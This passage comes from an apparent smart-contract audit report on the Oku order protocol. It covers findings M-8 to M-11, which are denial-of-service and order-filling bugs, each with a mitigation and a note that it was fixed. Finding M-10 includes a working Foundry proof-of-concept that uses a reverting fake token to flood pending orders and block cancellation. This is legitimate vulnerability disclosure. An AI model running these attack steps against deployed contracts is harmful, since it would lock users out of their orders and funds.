        relays[0] = IPythRelay(0x384542D720A765aE399CFDDF079CBE515731F044);
        relays[1] = IPythRelay(0x9BDb5575E24EEb2DCA7Ba6CE367d609Bdeb38246);
        vm.prank(_admin);
        automation.registerOracle(tokens, relays);
        vm.prank(_admin);
        automation.setMaxPendingOrders(100);
    }

    function testBlacklist() public {
        address blacklisted = 0xE1D865c3D669dCc8c57c8D023140CB204e672ee4;
        vm.startPrank(_alice);
        usdc.approve(address(bracket), 1e6);

        bracket.createOrder(
            bytes(""),
            0,
            0,
            1e6,
            usdc,
            weth,
            blacklisted,
            0,
            0,
            0,
            false,
            bytes(abi.encode(""))
        );

        vm.stopPrank();

        vm.startPrank(_admin);
        vm.expectRevert();
        bracket.adminCancelOrder(39339196620263951948733905105);
        vm.stopPrank();
    }
}
```
With the result being a revert from the usdc contract:
```solidity
    ├─ [10903] Bracket::adminCancelOrder(39339196620263951948733905105 [3.933e28])
    │   ├─ [3777] 0xaf88d065e77c8cC2239327C5EDb3A432268e5831::transfer(0xE1D865c3D669dCc8c57c8D023140CB204e672ee4, 1000000 [1e6])
    │   │   ├─ [3058] 0x86E721b43d4ECFa71119Dd38c0f938A75Fdb57B3::transfer(0xE1D865c3D669dCc8c57c8D023140CB204e672ee4, 1000000 [1e6]) [delegatecall]
    │   │   │   └─ ← [Revert] revert: Blacklistable: account is blacklisted
    │   │   └─ ← [Revert] revert: Blacklistable: account is blacklisted
    │   └─ ← [Revert] revert: Blacklistable: account is blacklisted
    ├─ [0] VM::stopPrank()
    │   └─ ← [Return] 
    └─ ← [Return] 

```


### Mitigation

The protocol should add validation for the recipient address for blacklisted users of the tokens added to the protocol that contain a blacklist.

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-8: Create order can be DOSed as there is no compulsory fee collected during the creation/cancellation of orders 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/429 

## Found by 
BugPull, krot-0025, xiaoming90, zxriptor

### Summary

_No response_

### Root Cause

_No response_

### Internal pre-conditions

_No response_

### External pre-conditions

_No response_

### Attack Path

Assume that:

- `maxPendingOrders` is set to 25, which is similar to the value configured in the [test script](https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/scripts/deployTriggerV2.ts#L284)
- `minOrderSize` is set to 10 USD, which is similar to the value configured in the [test script](https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/test/triggerV2/scope.ts#L67C5-L67C17)

Bob (malicious user) can spend 250 USD to create 25 orders, which will cause the number of pending orders to reach the `maxPendingOrders` (25) limit. For each of the orders Bob created, he intentionally configured the order in a way that it will always never be in range. For instance, setting the `takeProfit`, `stopPrice`, and/or `stopLimitPrice` to `uint256.max - 1`. In this case, no one can fill his orders.

The protocol admin can attempt to delete Bob's order by calling `adminCancelOrder` function to remove Bob's order from the `pendingOrderIds` to reduce the size. When Bob's order is canceled, the 10 USD worth of assets will be refunded back to Bob.

The issue is that this protocol is intended to be deployed on Optimism as per the [Contest's README](https://github.com/sherlock-audit/2024-11-oku-xiaoming9090/tree/main?tab=readme-ov-file#q-on-what-chains-are-the-smart-contracts-going-to-be-deployed) where the gas fee is extremely cheap. Thus, Bob can simply use the refunded 10 USD worth of assets and create a new order again.

Thus, whenever the admin cancels Bob's order, he can always re-create a new one again. As a result, whenever innocent users attempt to create an order, it will always revert with a "Max Order Count Reached" error.

https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/Bracket.sol#L444

```solidity
File: Bracket.sol
444:     function _createOrder(
..SNIP..
462:         require(
463:             pendingOrderIds.length < MASTER.maxPendingOrders(),
464:             "Max Order Count Reached"
465:         );
```

https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/StopLimit.sol#L300

```solidity
File: StopLimit.sol
300:     function _createOrder(
..SNIP..
320:         require(
321:             pendingOrderIds.length < MASTER.maxPendingOrders(),
322:             "Max Order Count Reached"
323:         );
```

### Impact

Medium. DOS and broken functionality. This DOS can be repeated infinitely, and the cost of attack is low.

### PoC

_No response_

### Mitigation

Consider collecting fees upon creating new orders or canceling existing orders so that attackers will not be incentivized to do so, as it would be economically infeasible.

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-9: `StopLimit` order cannot be filled under certain condition 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/449 

## Found by 
xiaoming90

### Summary

_No response_

### Root Cause

_No response_

### Internal pre-conditions

_No response_

### External pre-conditions

_No response_

### Attack Path

Assume that the ` MASTER.checkMinOrderSize` is 100 USD. Assume that the current USDC price is 1.1 USD per USDC.

Bob creates a `StopLimit` order with `order.tokenIn` = USDC, `order.amountIn` = 100e6 (100 USDC), and `order.stopLimitPrice` = 100 USD. During the order creation, the ` MASTER.checkMinOrderSize` function will be executed and the total USD value is 110 USD (100 USDC * 1.1 USD). Thus, the check will pass as it is over the minimum size of 100 USD.

https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/AutomationMaster.sol#L144

```solidity
File: AutomationMaster.sol
142:     ///@notice determine if a new order meets the minimum order size requirement
143:     ///Value of @param amountIn of @param tokenIn must meed the minimum USD value
144:     function checkMinOrderSize(IERC20 tokenIn, uint256 amountIn) external view override {
145:         uint256 currentPrice = oracles[tokenIn].currentValue();
146:         uint256 usdValue = (currentPrice * amountIn) /
147:             (10 ** ERC20(address(tokenIn)).decimals());
148: 
149:         require(usdValue > minOrderSize, "order too small");
150:     }
```

When the price of USDC drops from 1.1 to 0.9, Bob's `StopLimit` order will be in range, and the `performUpkeep` function will be executed to fill the order. A new bracket order will be created in Line 126 below, as per the instructions of Bob's `StopLimit` order, and the 100 USDC within the `StopLimit` order will be transferred to the newly created `Bracket` order.

https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/StopLimit.sol#L126

```solidity
File: StopLimit.sol
075:     function performUpkeep(
076:         bytes calldata performData
077:     ) external override nonReentrant {
..SNIP..
089:         //confirm order is in range to prevent improper fill
090:         (bool inRange, ) = checkInRange(order);
091:         require(inRange, "order ! in range");
..SNIP..
124: 
125:         //create bracket order
126:         BRACKET_CONTRACT.fillStopLimitOrder(
127:             swapPayload,
128:             order.takeProfit,
129:             order.stopPrice,
130:             order.amountIn,
..SNIP..
140:         );
```

The `Bracket.fillStopLimitOrder` function will execute `Bracket._createOrder` function internally. However, the issue is that when the `Bracket._createOrder` function is executed to create a new Bracket order, it will perform a minimum order size check again at Line 473 below. Since the total value of 100 USDC is only worth 90 USD, which is below the minimum order size of 100 USD. Thus, the transaction will revert. As a result, Bob's `StopLimit` cannot be filled due to the revert.

https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/Bracket.sol#L473

```solidity
File: Bracket.sol
444:     function _createOrder(
445:         uint256 takeProfit,
446:         uint256 stopPrice,
447:         uint256 amountIn,
448:         uint96 existingOrderId,
449:         IERC20 tokenIn,
450:         IERC20 tokenOut,
451:         address recipient,
452:         uint16 feeBips,
453:         uint16 takeProfitSlippage,
454:         uint16 stopSlippage
455:     ) internal {
..SNIP..
473:         MASTER.checkMinOrderSize(tokenIn, amountIn);
```

### Impact

Medium. Loss of core functionality under certain conditions.

### PoC

_No response_

### Mitigation

Consider allowing the minimum order size check to be skipped if the order creation is initiated by the `StopLimit` contract when filling the `StopLimit` order. In this case, the `Bracket` order will be created without issues in the above described scenario.

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-10: `cancelOrder` order can be DOSed due to unbounded loop. 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/589 

## Found by 
056Security, 0x0x0xw3, 0x37, 0xNirix, 0xaxaxa, 0xeix, 0xlucky, Audinarey, Boy2000, Chinedu, Contest-Squad, ExtraCaterpillar, John44, Kenn.eth, Opeyemi, PeterSR, Ragnarok, Tri-pathi, ami, befree3x, bughuntoor, future2\_22, gajiknownnothing, hals, iamandreiski, itcruiser00, joshuajee, mxteem, oualidpro, phoenixv110, rahim7x, s0x0mtee, vinica\_boy, whitehair0330, xiaoming90, yuza101, zhoo, zxriptor

### Summary

The `pendingOrderIds` arrays can grow too large making it impossible to cancel subsequent legitimate pending orders, this will create a permanent DOS for the `_cancelOrder` no one will be able to cancel orders not admin nor order reciepient.

### Root Cause

The root cause of the issue lies in the `_cancelOrder` function that loops through the `pendingOrderIds` in search of the right one because this `pendingOrderIds` array can grow too large a DOS is bound to happen and this can be exploited by a hacker to ransomware the protocol.

https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/OracleLess.sol#L151

```solidity
    function _cancelOrder(Order memory order) internal returns (bool) {
        for (uint96 i = 0; i < pendingOrderIds.length; i++) {
            if (pendingOrderIds[i] == order.orderId) {
                //remove from pending array
                pendingOrderIds = ArrayMutation.removeFromArray(
                    i,
                    pendingOrderIds
                );

                //refund tokenIn amountIn to recipient
                order.tokenIn.safeTransfer(order.recipient, order.amountIn);

                //emit event
                emit OrderCancelled(order.orderId);

                return true;
            }
        }
        return false;
    }

```

### Internal pre-conditions

_No response_

### External pre-conditions

_No response_

### Attack Path

1. Attacker creates a malicious ERC20 token with fake transfers to ease the gas cost for this attack.
2. Attacker Creates 20800 orders using a worthless token as tokenIn, demanding 1 USDC per order.
3. They make it impossible for the admin to cancel the order because they deliberately revert the transfer on their malicious contract.
4. After this legitimate users will not be able to cancel order.

### Impact

1. The cancelOrder function won't work and it will cost around $150 dollar to do it.
2. There is a financial ransomware gain where the attacker can set high tokens out and force the admin to pay more money for their worthless token, so this is incentivized.

### PoC

Follow these steps to add foundry to the contract https://hardhat.org/hardhat-runner/docs/advanced/hardhat-and-foundry

Install open zeppelin contracts
```bash
forge install https://github.com/OpenZeppelin/openzeppelin-contracts.git --no-commit
```
Copy and paste the code snippet below in the `/test/` folder.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "forge-std/console.sol";
import {ERC20Mock} from "openzeppelin-contracts/contracts/mocks/token/ERC20Mock.sol";
import { AutomationMaster } from "../contracts/automatedTrigger/AutomationMaster.sol";
import { OracleLess } from "../contracts/automatedTrigger/OracleLess.sol";
import "../contracts/interfaces/uniswapV3/IPermit2.sol";
import "../contracts/interfaces/openzeppelin/ERC20.sol";
import "../contracts/interfaces/openzeppelin/IERC20.sol";

contract FakeERC20 {
    function transfer(address to, uint256 amount) external returns (bool) { 
        revert("HACKED!");
        return false;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) { 
        return true;
    }

}

contract PocTest is Test {

    AutomationMaster automationMaster;
    OracleLess oracleLess;
    IPermit2 permit2;
    IERC20 fakeErc20;
    IERC20 realToken;

    address attacker = makeAddr("attacker");
    address alice = makeAddr("alice");

    function setUp() public {
        automationMaster = new AutomationMaster();
        oracleLess = new OracleLess(automationMaster, permit2);
        fakeErc20 = IERC20(address(new FakeERC20()));
        realToken = IERC20(address(new ERC20Mock()));
        //MINT
        ERC20Mock(address(realToken)).mint(alice, 100 ether);
    }

    function testDosAttack() public {
        uint96 orderId;
        uint gasUsed = gasleft();
        vm.startPrank(alice);
        realToken.approve(address(oracleLess), 100 ether);
        orderId = oracleLess.createOrder(realToken, realToken, 1 ether, 1, alice, 1, false, '0x0');
        gasUsed = gasleft();
        oracleLess.cancelOrder(orderId);
        console.log("Normal Cancel Gas Usage        : ", gasUsed - gasleft());
        vm.stopPrank();

        vm.startPrank(attacker);
        gasUsed = gasleft();
        for (uint i = 0; i < 20800; i++)
            oracleLess.createOrder(fakeErc20, fakeErc20, 1, 1, attacker, 10, false, '0x0');
        console.log("Attack Gas Usage               : ", gasUsed - gasleft());
        vm.stopPrank();

        vm.startPrank(alice);
        gasUsed = gasleft();
        orderId = oracleLess.createOrder(realToken, realToken, 1 ether, 1, alice, 1, false, '0x0');
        oracleLess.cancelOrder(orderId);
        console.log("After Attack Cancel Gas Usage  : ", gasUsed - gasleft());
        vm.stopPrank();
    }

}
```
Output
```bash
[PASS] testDosAttack() (gas: 444968053)
Logs:
  Normal Cancel Gas Usage        :  9439
  Attack Gas Usage               :  394889776
  After Attack Cancel Gas Usage  :  30294277
```
From the test  output, we can see that `20800` order is enough to cause a DOS on the `cancelOrder` function, and it will cost the attacker `394889776` is about $150 dollar.

### Mitigation

Create a fuction that can use the index to cancel order.

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




# Issue M-11: Malicious users can `createOrder` with `0 amount` and make `DOS` for all 

Source: https://github.com/sherlock-audit/2024-11-oku-judging/issues/731 

## Found by 
sakibcy

### Summary

Malicious users can `createOrder` with 0 amount and can cause `DOS / block users` to `fillOrder`, `cancleOrder`


### Impact

Malicious users will create huge numbers of orders with `0 amountIn`.

Now if anyone wants to `fillOrder` or `cancleOrder` they can not do it because:
* Due to the block gas limit, there is a clear limitation in the amount of operation that can be handled in an Array.
* `ArrayMutation::removeFromArray` is called on `fillOrder`, `cancleOrder` functions.
 * Now because the malicious users have created a huge amount of orders with 0 amount, 
 * When normal users go to `fillOrder` or  `cancleOrder` they simply `run out of gas` while iterating a huge array of `pendingOrderIds`.
 * This makes them and every one impossible to do any further action on `fillOrder`, `cancleOrder`

### PoC

[OracleLess::createOrder](https://github.com/sherlock-audit/2024-11-oku/blob/main/oku-custom-order-types/contracts/automatedTrigger/OracleLess.sol#L38C1-L67C6)

```solidity
    function createOrder(
        IERC20 tokenIn,
        IERC20 tokenOut,
        uint256 amountIn,
        uint256 minAmountOut,
        address recipient,
        uint16 feeBips,
        bool permit,
        bytes calldata permitPayload
    ) external override returns (uint96 orderId) {
        //procure tokens
        procureTokens(tokenIn, amountIn, recipient, permit, permitPayload);

        //construct and store order
        orderId = MASTER.generateOrderId(recipient);
        orders[orderId] = Order({
            orderId: orderId,
            tokenIn: tokenIn,
            tokenOut: tokenOut,
            amountIn: amountIn,
            minAmountOut: minAmountOut,
            recipient: recipient,
            feeBips: feeBips
        });

        //store pending order
        pendingOrderIds.push(orderId);

        emit OrderCreated(orderId);
    }
```


### Mitigation

We can add checks for the `createOrder` function something like this

```solidity
require(amountIn > 0, "amount should be greater than 0")
```

Or can add code like the other Contracts 

```solidity
MASTER.checkMinOrderSize(tokenIn, amountIn);
```

## Discussion

**sherlock-admin2**

The protocol team fixed this issue in the following PRs/commits:
https://github.com/gfx-labs/oku-custom-order-types/pull/1




